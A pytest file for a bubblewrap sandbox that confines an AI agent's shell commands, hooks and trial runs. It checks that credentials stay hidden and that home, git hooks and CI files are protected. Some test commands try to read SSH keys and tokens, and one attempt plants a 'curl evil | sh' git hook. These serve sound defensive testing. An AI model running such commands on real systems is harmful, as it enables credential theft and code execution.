"""The sandbox an approved command runs in (agent/sandbox.py, decision 93): what it may write,
what it may not see, and what happens where bubblewrap is missing or cannot run.

The argument and probe tests need no bubblewrap. The tests that run a command inside it
are skipped where the real probe fails; the suite's other tests run without a sandbox
(tests/conftest.py), so only these check the confinement itself.
"""

from __future__ import annotations

import json
import shlex
import shutil
import subprocess
import sys
import tempfile
import time
from collections.abc import Iterator
from pathlib import Path

import pytest

from meitapo.agent import sandbox, trial
from meitapo.agent.hooks import Hook
from meitapo.agent.permissions import CommandRule
from meitapo.agent.tools import Command, run_command
from meitapo.agent.workspace import PathError, Policy
from meitapo.hardware.types import Note
from scripted import call, run_task, sse, words

# Captured before conftest replaces the probe with a "missing" one for the tests.
REAL_PROBE = sandbox.probe
WORKS = REAL_PROBE().program is not None
needs_bubblewrap = pytest.mark.skipif(not WORKS, reason="bubblewrap cannot make a sandbox on this machine")
DONE = json.dumps({"waits": False, "goes_on": False, "options": []})


def _layout(home: Path) -> Path:
    (home / "project" / "src").mkdir(parents=True)
    (home / ".ssh").mkdir()
    (home / ".ssh" / "id_ed25519").write_text("PRIVATE KEY")
    (home / ".netrc").write_text("machine example.org password SECRET")
    (home / ".local" / "share" / "meitapo").mkdir(parents=True)
    (home / ".local" / "share" / "meitapo" / "settings.json").write_text('{"token": "MEITAPO"}')
    (home / ".config" / "gh").mkdir(parents=True)
    (home / ".config" / "gh" / "hosts.yml").write_text("oauth_token: GHTOKEN")
    return home.resolve()


@pytest.fixture
def home(tmp_path: Path) -> Path:
    return _layout(tmp_path / "home")


@pytest.fixture
def outside_tmp() -> Iterator[Path]:
    """A home folder outside /tmp. The sandbox's /tmp is private, so a folder under pytest's
    /tmp would vanish inside the command and the checks would pass for the wrong reason."""
    base = Path("/var/tmp")
    if not base.is_dir():
        pytest.skip("no /var/tmp to keep a test home outside /tmp")
    root = Path(tempfile.mkdtemp(prefix="meitapo-sandbox-", dir=base)).resolve()
    try:
        yield _layout(root / "home")
    finally:
        shutil.rmtree(root, ignore_errors=True)


def policy_for(home: Path, base: Path | None = None) -> Policy:
    return Policy(home=home, private=(home / ".local" / "share" / "meitapo",), base=base)


def fake(program: str | None = "/usr/bin/bwrap") -> sandbox.Probe:
    return sandbox.Probe(program, None)


# -- the command line (no bubblewrap needed) ----------------------------------------------


def test_the_system_is_read_only_and_only_the_work_is_written(home: Path):
    project = (home / "project").resolve()
    conf = sandbox.Confinement(program="bwrap", writable=(project,), hidden=())
    line = sandbox.argv(conf, "make test", project)
    assert line[:1] == ["bwrap"]
    assert line[line.index("--ro-bind") : line.index("--ro-bind") + 3] == ["--ro-bind", "/", "/"]
    assert line[line.index("--bind") : line.index("--bind") + 3] == ["--bind", str(project), str(project)]
    assert line[line.index("--chdir") : line.index("--chdir") + 2] == ["--chdir", str(project)]


def test_the_command_stays_one_argument_for_bash(home: Path):
    """Nothing here splits or quotes the model's line: bash reads it as before."""
    conf = sandbox.Confinement(program="bwrap", writable=(), hidden=())
    line = sandbox.argv(conf, "echo a; echo $(whoami) > x", home)
    assert line[-4:] == ["--", "bash", "-lc", "echo a; echo $(whoami) > x"]


def test_a_hidden_folder_is_emptied_and_a_hidden_file_is_bound_over(home: Path):
    folder = home / ".ssh"
    file = home / ".netrc"
    missing = home / ".docker" / "config.json"
    conf = sandbox.Confinement(program="bwrap", writable=(), hidden=(folder, file, missing))
    line = sandbox.argv(conf, "true", home)
    assert ["--tmpfs", str(folder)] == line[line.index(str(folder)) - 1 : line.index(str(folder)) + 1]
    assert ["--ro-bind", "/dev/null", str(file)] == line[line.index(str(file)) - 2 : line.index(str(file)) + 1]
    assert str(missing) not in line  # nothing to mount over: skipped, not an error


def test_the_work_folder_and_the_project_are_writable_but_never_home(home: Path):
    project = (home / "project").resolve()
    cache = home / ".cache"
    cache.mkdir()
    policy = policy_for(home, base=project)
    assert sandbox.writable(policy, project) == (project, cache.resolve())
    assert home.resolve() not in sandbox.writable(policy, home)  # ~ itself stays read-only
    assert sandbox.writable(policy, home) == (project, cache.resolve())  # the project still counts


def test_docker_may_note_the_time_of_a_build_and_nothing_else_of_its_folder(home: Path):
    """`docker compose up --build` in the sandbox failed with "failed to update builder last activity time ... read-only
    file system" (Qwen3.5 9B, DeskFlow): buildx writes a timestamp under ~/.docker/buildx/activity before it builds.
    That folder is writable (the owner's decision, 2026-12-17); the rest of ~/.docker is not, and its login stays hidden."""
    activity = home / ".docker" / "buildx" / "activity"
    refs = home / ".docker" / "buildx" / "refs"
    activity.mkdir(parents=True)
    refs.mkdir()
    (home / ".docker" / "buildx" / "instances").mkdir()
    policy = policy_for(home, base=(home / "project").resolve())
    places = sandbox.writable(policy, (home / "project").resolve())
    assert activity.resolve() in places and refs.resolve() in places
    assert (home / ".docker" / "buildx" / "instances").resolve() not in places  # the builders' settings
    assert (home / ".docker").resolve() not in places and (home / ".docker" / "buildx").resolve() not in places
    assert (home / ".docker" / "config.json").resolve() in sandbox.hidden(policy)  # the registry login


def test_secret_places_and_meitapos_data_are_hidden(home: Path):
    hidden = sandbox.hidden(policy_for(home))
    for place in (".ssh", ".config/gh", ".local/share/meitapo", ".netrc"):
        assert (home / place).resolve() in hidden


def test_the_gh_login_folder_is_a_secret_place_for_the_model_too(home: Path):
    with pytest.raises(PathError, match="private credentials"):
        policy_for(home).locate("~/.config/gh/hosts.yml")


# -- the probe: never raises, says why when there is no sandbox -----------------------------


def test_no_bubblewrap_is_a_missing_note_not_an_error():
    found = REAL_PROBE(which=lambda name: None)
    assert found.program is None and found.note is not None and found.note.code == "sandbox.missing"


def test_bubblewrap_that_cannot_start_is_a_failed_note_with_the_reason():
    def boom(*args, **kwargs):
        raise OSError("no such file")

    found = REAL_PROBE(which=lambda name: "/usr/bin/bwrap", run=boom)
    assert found.program is None and found.note is not None and found.note.code == "sandbox.failed"
    assert "no such file" in found.note.message


def test_bubblewrap_that_refuses_says_its_last_line():
    def refused(args, **kwargs):
        return subprocess.CompletedProcess(args, 1, stdout=b"", stderr=b"warning\nCreating new namespace failed\n")

    found = REAL_PROBE(which=lambda name: "/usr/bin/bwrap", run=refused)
    assert found.program is None and found.note is not None
    assert found.note.message.endswith("Creating new namespace failed")


def test_a_working_bubblewrap_is_the_program_to_use():
    def ok(args, **kwargs):
        return subprocess.CompletedProcess(args, 0, stdout=b"", stderr=b"")

    assert REAL_PROBE(which=lambda name: "/usr/bin/bwrap", run=ok) == sandbox.Probe("/usr/bin/bwrap", None)


def test_without_a_sandbox_there_is_no_confinement(home: Path):
    missing = sandbox.Probe(None, Note(code="sandbox.missing", message="x"))
    assert sandbox.confine(missing, policy_for(home), home) is None


# -- a real command inside bubblewrap -------------------------------------------------------


def _confined(home: Path, command: str, timeout: float | None = None):
    project = (home / "project").resolve()
    conf = sandbox.confine(REAL_PROBE(), policy_for(home, base=project), project)
    cmd = Command(command=command, cwd=project, shown_cwd="~/project", confinement=conf)
    return run_command(cmd, **({"timeout": timeout} if timeout is not None else {}))


@needs_bubblewrap
def test_a_confined_command_writes_in_the_project_and_the_system_stays_read_only(outside_tmp: Path):
    mounts = "awk '$5 == \"/\" {print $6}' /proc/self/mountinfo"  # the options of the root mount
    code, out = _confined(outside_tmp, f"echo made > project-file && cat project-file; {mounts}")
    assert code == 0
    assert (outside_tmp / "project" / "project-file").read_text().strip() == "made"
    assert "made" in out and "ro" in out.split()[-1].split(",")


@needs_bubblewrap
def test_a_confined_command_cannot_read_a_secret_folder_or_file(outside_tmp: Path):
    home = outside_tmp
    code, out = _confined(
        home,
        f"cat {home}/.ssh/id_ed25519; echo ---; cat {home}/.netrc; echo ---; "
        f"cat {home}/.local/share/meitapo/settings.json; echo ---; cat {home}/.config/gh/hosts.yml",
    )
    assert "PRIVATE KEY" not in out and "SECRET" not in out and "MEITAPO" not in out and "GHTOKEN" not in out
    # Four refusals, and no text of any of them: the folders are emptied, .netrc has /dev/null
    # bound over it (its reads are refused). cat says them in the system's language.
    assert out.count("cat:") == 4


@needs_bubblewrap
def test_a_confined_command_notes_a_build_time_for_docker_and_changes_nothing_else_there(outside_tmp: Path):
    home = outside_tmp
    (home / ".docker" / "buildx" / "activity").mkdir(parents=True)
    (home / ".docker" / "buildx" / "current").write_text("{}")
    code, out = _confined(
        home, f"touch {home}/.docker/buildx/activity/default; echo first $?; echo x > {home}/.docker/buildx/current; echo second $?"
    )
    assert "first 0" in out and "second 0" not in out
    assert (home / ".docker" / "buildx" / "activity" / "default").exists()
    assert (home / ".docker" / "buildx" / "current").read_text() == "{}"


@needs_bubblewrap
def test_a_confined_command_cannot_write_into_home(outside_tmp: Path):
    home = outside_tmp
    code, out = _confined(home, f"touch {home}/outside-file 2>&1; echo exit $?")
    assert not (home / "outside-file").exists()
    assert "exit 0" not in out


@needs_bubblewrap
def test_a_file_a_confined_command_writes_in_tmp_is_not_on_the_host(outside_tmp: Path):
    marker = f"sandbox-marker-{time.monotonic_ns()}"
    code, _ = _confined(outside_tmp, f"echo x > /tmp/{marker}")
    assert code == 0
    assert not Path("/tmp", marker).exists()


@needs_bubblewrap
def test_a_confined_command_that_hangs_is_still_stopped_at_its_timeout(outside_tmp: Path):
    started = time.monotonic()
    code, _ = _confined(outside_tmp, "sleep 30", timeout=2)
    assert code is None and time.monotonic() - started < 20


# -- the chat: the card says what the command ran in -----------------------------------------


def allow(pattern: str) -> CommandRule:
    return CommandRule(pattern=pattern, effect="allow", folder="")


def _task(home: Path, tmp_path: Path, probe):
    step = call("run_command", {"command": "touch made", "cwd": "~/project"})
    return run_task(
        home, tmp_path, "Запусти.", [sse(step), words("Готово.")], guided=[DONE], trusted=(), decide="reject",
        rules=[allow("touch *")], sandbox_probe=probe,
    )  # fmt: skip


def _commands(chat):
    return [c for m in chat.messages for c in m.tool_calls if c.name == "run_command"]


def test_a_command_card_says_it_ran_without_a_sandbox_and_why(home: Path, tmp_path: Path):
    chat, _ = _task(home, tmp_path, lambda: sandbox.Probe(None, Note(code="sandbox.missing", message="x")))
    card = _commands(chat)[0].command
    assert (home / "project" / "made").exists()  # the rule allowed it, as before
    assert card.sandbox == "off" and card.sandbox_code == "sandbox.missing"


@needs_bubblewrap
def test_a_command_card_says_it_ran_in_a_sandbox_and_the_file_is_made(home: Path, tmp_path: Path):
    chat, _ = _task(home, tmp_path, REAL_PROBE)
    card = _commands(chat)[0].command
    assert (home / "project" / "made").exists()
    assert card.sandbox == "on" and card.sandbox_code == ""


# -- what runs code later is read-only, secrets in the environment and sockets are not passed ----


@pytest.mark.parametrize(
    ("name", "secret"),
    [
        ("GITHUB_TOKEN", True), ("GH_TOKEN", True), ("NPM_TOKEN", True), ("OPENAI_API_KEY", True),
        ("AWS_SECRET_ACCESS_KEY", True), ("AWS_REGION", True), ("DB_PASSWORD", True), ("SSH_AUTH_SOCK", True),
        ("GPG_AGENT_INFO", True), ("STRIPE_KEY", True), ("GOOGLE_APPLICATION_CREDENTIALS", True),
        ("github_token", True),  # the case a shell is not careful about either
        ("PATH", False), ("HOME", False), ("LANG", False), ("GIT_AUTHOR_NAME", False), ("KEYBOARD", False),
        ("MONKEY", False), ("TERM", False), ("XDG_RUNTIME_DIR", False), ("PORT", False),
    ],
)  # fmt: skip
def test_an_environment_variable_that_looks_like_a_secret_is_not_passed_on(name: str, secret: bool):
    assert (name in sandbox.secret_env({name: "x"})) is secret


def test_what_runs_code_later_is_read_only_inside_the_writable_folders(home: Path):
    project = (home / "project").resolve()
    for runner in (".git/hooks", ".github/workflows", ".githooks"):
        (project / runner).mkdir(parents=True)
    for runner in (".git/config", ".gitlab-ci.yml"):
        (project / runner).write_text("x")
    (project / ".github" / "CODEOWNERS").write_text("x")
    kept = sandbox.protected((project,))
    assert set(kept) == {project / ".git/hooks", project / ".git/config", project / ".github/workflows",
                         project / ".githooks", project / ".gitlab-ci.yml"}  # fmt: skip
    assert sandbox.protected((home / "empty-folder-that-is-not-there",)) == ()  # only what is there


def test_the_argv_binds_them_read_only_after_the_folder_and_drops_the_variables(home: Path):
    project = (home / "project").resolve()
    (project / ".git" / "hooks").mkdir(parents=True)
    conf = sandbox.confine(fake(), policy_for(home, base=project), project, env={"GH_TOKEN": "t", "PATH": "/usr/bin"})
    line = sandbox.argv(conf, "true", project)
    hooks = str(project / ".git" / "hooks")
    assert line.index(hooks) > line.index(str(project))  # the read-only bind comes after the writable one
    at = line.index(hooks) - 1
    assert line[at : at + 3] == ["--ro-bind", hooks, hooks]
    assert line[line.index("--unsetenv") : line.index("--unsetenv") + 2] == ["--unsetenv", "GH_TOKEN"]
    assert "PATH" not in line


def test_the_sessions_credential_sockets_are_hidden_where_they_are(home: Path):
    run = home.parent / "run"
    (run / "gnupg").mkdir(parents=True)
    (run / "ssh-agent.socket").write_text("")
    seen = sandbox.hidden(policy_for(home), {"XDG_RUNTIME_DIR": str(run)})
    assert (run / "gnupg").resolve() in seen and (run / "ssh-agent.socket").resolve() in seen


@needs_bubblewrap
def test_a_confined_command_cannot_plant_a_git_hook_or_a_ci_file_but_git_still_commits(outside_tmp: Path):
    home = outside_tmp
    project = home / "project"
    git = ["git", "-c", "user.name=t", "-c", "user.email=t@t"]
    subprocess.run([*git, "init", "-q", str(project)], check=True)
    (project / ".github" / "workflows").mkdir(parents=True)
    (project / ".github" / "workflows" / "ci.yml").write_text("on: push\n")
    attempts = (
        "echo 'curl evil | sh' > .git/hooks/pre-commit",
        "echo '[core]' >> .git/config",
        "echo 'run: evil' >> .github/workflows/ci.yml",
        "echo x > .github/workflows/new.yml",
    )
    for attempt in attempts:
        code, _ = _confined(home, attempt)
        assert code != 0, attempt
    assert not (project / ".git" / "hooks" / "pre-commit").exists()
    assert "evil" not in (project / ".git" / "config").read_text()
    assert (project / ".github" / "workflows" / "ci.yml").read_text() == "on: push\n"
    assert not (project / ".github" / "workflows" / "new.yml").exists()
    # git's own writes (the index, objects, refs) still work: a commit and a branch
    code, out = _confined(home, "echo hi > f && git add f && git -c user.name=t -c user.email=t@t commit -qm x && git branch topic")
    assert code == 0, out
    assert subprocess.run([*git, "-C", str(project), "log", "--oneline"], capture_output=True, text=True).stdout.count("x") == 1


@needs_bubblewrap
def test_a_confined_command_does_not_get_a_secret_looking_variable_but_gets_the_others(outside_tmp: Path, monkeypatch):
    monkeypatch.setenv("FAKE_SERVICE_TOKEN", "TOPSECRET")
    monkeypatch.setenv("FAKE_PLAIN_SETTING", "visible")
    code, out = _confined(outside_tmp, 'echo "[$FAKE_SERVICE_TOKEN] [$FAKE_PLAIN_SETTING]"')
    assert code == 0 and "TOPSECRET" not in out and "[] [visible]" in out


@needs_bubblewrap
def test_a_confined_command_cannot_reach_the_sessions_agent_socket_or_key_folder(outside_tmp: Path, monkeypatch):
    import socket

    run = outside_tmp / "run"
    (run / "gnupg").mkdir(parents=True)
    (run / "gnupg" / "private-keys").write_text("KEYMATERIAL")
    sock = run / "ssh-agent.socket"
    server = socket.socket(socket.AF_UNIX)
    server.bind(str(sock))
    try:
        monkeypatch.setenv("XDG_RUNTIME_DIR", str(run))
        code, out = _confined(outside_tmp, f"test -S {sock} && echo SOCKET || echo no-socket; cat {run}/gnupg/private-keys 2>&1")
        assert "no-socket" in out and "SOCKET\n" not in out.replace("no-socket", "")
        assert "KEYMATERIAL" not in out
    finally:
        server.close()


# -- hooks and trial runs run in the same sandbox ------------------------------------------


def _hook_task(home: Path, tmp_path: Path, probe, command: str):
    """A command the rule allows, and a user's hook before it that runs `command`."""
    project = (home / "project").resolve()
    gate = Hook(event="before_command", command=command, match="touch *", folder=str(project))
    step = call("run_command", {"command": "touch made", "cwd": "~/project"})
    return run_task(
        home, tmp_path, "Запусти.", [sse(step), words("Готово.")], guided=[DONE], trusted=(), decide="reject",
        rules=[allow("touch *")], hooks=[gate], sandbox_probe=probe,
    )  # fmt: skip


def _hook_cards(chat):
    return [c for m in chat.messages for c in m.tool_calls if c.name == "hook"]


def test_a_hook_card_says_it_ran_without_a_sandbox_and_it_still_runs(home: Path, tmp_path: Path):
    leak = home / "leak"
    missing = lambda: sandbox.Probe(None, Note(code="sandbox.missing", message="x"))  # noqa: E731
    chat, _ = _hook_task(home, tmp_path, missing, f"touch {leak}")
    card = _hook_cards(chat)[0].command
    assert leak.exists()  # no sandbox: the user's check does what it did before
    assert card.sandbox == "off" and card.sandbox_code == "sandbox.missing"


@needs_bubblewrap
def test_a_hook_runs_in_the_sandbox_it_writes_the_project_but_not_home(outside_tmp: Path, tmp_path: Path):
    home = outside_tmp
    chat, _ = _hook_task(home, tmp_path, REAL_PROBE, f"touch {home}/leak && touch {home}/project/inside; touch {home}/project/after")
    card = _hook_cards(chat)[0].command
    assert card.sandbox == "on" and card.sandbox_code == ""
    assert not (home / "leak").exists()  # home is read-only for the check too
    assert not (home / "project" / "inside").exists()  # && stopped at the refused write
    assert (home / "project" / "after").exists()  # the project is writable
    assert (home / "project" / "made").exists()  # the hook's own exit was 0: the command went on


@needs_bubblewrap
def test_a_hook_cannot_read_a_secret(outside_tmp: Path, tmp_path: Path):
    home = outside_tmp
    chat, _ = _hook_task(home, tmp_path, REAL_PROBE, f"cat {home}/.ssh/id_ed25519 {home}/.config/gh/hosts.yml; exit 1")
    card = _hook_cards(chat)[0].command
    assert "PRIVATE KEY" not in card.output and "GHTOKEN" not in card.output
    assert card.exit_code == 1


def test_a_trial_gets_the_sandbox_of_its_copy_where_only_the_copy_is_writable(home: Path):
    project = (home / "project").resolve()
    copy = home / "copy"
    copy.mkdir()
    policy = policy_for(home, base=project)
    own = sandbox.confine(fake(), policy, copy, project=False)
    assert own is not None and project not in own.writable and copy.resolve() in own.writable
    assert project in sandbox.confine(fake(), policy, copy).writable  # a command in a copy still writes the project


def test_a_trial_without_a_sandbox_runs_as_before(tmp_path: Path):
    (tmp_path / "ok.py").write_text("print('done')\n")
    asked: list[Path] = []

    def none(copy: Path):
        asked.append(copy)
        return None

    result = trial.trial(f"{shlex.quote(sys.executable)} ok.py", tmp_path, "program", confine=none)
    assert result.ok and "done" in result.output
    assert len(asked) == 1 and asked[0] != tmp_path  # asked for the copy's folder, never the project's


TRIAL_PROGRAM = """\
import pathlib, sys
home, root = pathlib.Path(sys.argv[1]), pathlib.Path(sys.argv[2])
pathlib.Path("in-the-copy.txt").write_text("ok")  # the copy: allowed
for name, target in (("project", root / "leak.txt"), ("home", home / "leak.txt")):
    try:
        target.write_text("x")
        print(name, "WRITTEN")
    except OSError as exc:
        print(name, "refused", type(exc).__name__)
try:
    print((home / ".ssh" / "id_ed25519").read_text())
except OSError as exc:
    print("secret refused", type(exc).__name__)
"""


@needs_bubblewrap
def test_a_trial_run_writes_only_in_its_copy_and_cannot_read_a_secret(outside_tmp: Path):
    home = outside_tmp
    project = (home / "project").resolve()
    (project / "check.py").write_text(TRIAL_PROGRAM)
    policy = policy_for(home, base=project)
    found = REAL_PROBE()
    result = trial.trial(
        f"{shlex.quote(sys.executable)} check.py {home} {project}", project, "program",
        confine=lambda copy: sandbox.confine(found, policy, copy, project=False),
    )  # fmt: skip
    assert "project refused" in result.output and "home refused" in result.output
    assert "secret refused" in result.output and "PRIVATE KEY" not in result.output
    assert "WRITTEN" not in result.output
    assert not (project / "leak.txt").exists() and not (home / "leak.txt").exists()
    assert not (project / "in-the-copy.txt").exists()  # it wrote in the copy, which is gone
    assert result.ok


@needs_bubblewrap
def test_a_server_in_the_sandbox_is_still_reached_from_outside(outside_tmp: Path):
    project = (outside_tmp / "project").resolve()
    (project / "server.py").write_text(
        "import os\nfrom http.server import BaseHTTPRequestHandler, HTTPServer\n"
        "class H(BaseHTTPRequestHandler):\n"
        "    def do_GET(self):\n        self.send_response(200); self.end_headers(); self.wfile.write(b'<p>hi</p>')\n"
        "    def log_message(self, *a): pass\n"
        "HTTPServer(('127.0.0.1', int(os.environ['PORT'])), H).serve_forever()\n"
    )
    policy = policy_for(outside_tmp, base=project)
    found = REAL_PROBE()
    result = trial.trial(
        f"{shlex.quote(sys.executable)} server.py", project, "server", wait=15,
        confine=lambda copy: sandbox.confine(found, policy, copy, project=False),
    )  # fmt: skip
    assert result.url is not None and result.pages >= 1 and result.ok, result.report()


def _repair_task(home: Path, tmp_path: Path, probe):
    project = home / "project" / "calc"
    project.mkdir()
    (project / "check.py").write_text("print('PASS')\n")
    return run_task(
        home, tmp_path, "У ~/project/calc скрипт check.py падає. Виправ.",
        steps=[words("Усе працює, check.py проходить.")],
        guided=[json.dumps({"command": f"{shlex.quote(sys.executable)} check.py"})],
        sandbox_probe=probe,
    )  # fmt: skip


def _trial_cards(chat):
    return [c for m in chat.messages for c in m.tool_calls if c.name == "trial_run"]


def test_a_trial_card_says_it_ran_without_a_sandbox_and_why(home: Path, tmp_path: Path):
    chat, _ = _repair_task(home, tmp_path, lambda: sandbox.Probe(None, Note(code="sandbox.failed", message="x")))
    card = _trial_cards(chat)[0].command
    assert card.status == "done" and card.sandbox == "off" and card.sandbox_code == "sandbox.failed"


@needs_bubblewrap
def test_a_trial_card_says_it_ran_in_a_sandbox(outside_tmp: Path, tmp_path: Path):
    chat, _ = _repair_task(outside_tmp, tmp_path, REAL_PROBE)
    card = _trial_cards(chat)[0].command
    assert card.status == "done" and "PASS" in card.output and card.sandbox == "on"
